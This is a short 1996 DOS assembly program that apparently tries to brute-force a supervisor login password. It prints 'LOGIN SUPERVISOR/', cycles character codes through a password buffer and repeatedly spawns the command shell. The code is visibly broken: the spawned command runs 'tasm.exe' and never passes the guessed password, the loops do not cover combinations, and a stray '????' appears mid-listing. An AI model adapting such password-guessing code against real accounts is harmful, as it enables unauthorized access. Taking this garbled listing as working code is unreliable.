; 28.12.96
; Конюхов Д.Л.

.MODEL SMALL

include msystem.mac
include sys.mac
include conio.mac
include say.m

LEN_PAROL	=	15

.CODE

begin	START,100h,BEG,L

login	db 'LOGIN SUPERVISOR/'
parol	db LEN_PAROL dup(0),0
f_s	db '%S',0
beg_key	db 1
end_key	db 200
senv	db 'COMSPEC',0
pathcom db 24 dup(0)
sparm	db 11,'/C tasm.exe',0Dh,0

BEG:

	initsys
	initcon
	setcolor <01110000b>
	clrscr
	setcolor <01111111b>
	sayxy	<1,10,@ login,@ f_s>
	farrelease <* CS,0 size_com+size_stack>

	for	BX, 0, LEN_PAROL-1
	 for	CL, beg_key, end_key
	  mov	parol[BX], CL
	  push	CX
	  push	BX
	  getenv	<@ senv,@ pathcom>
????	  sayxy	<18,10,@ parol,@ f_s>
	  command	<@ pathcom,@ sparm>
	  if$	<c>
	   mov	word ptr sparm, AX
	  endif$
	  pop	BX
	  pop	CX
	 endfor
	endfor

	halt	<1>

end	START
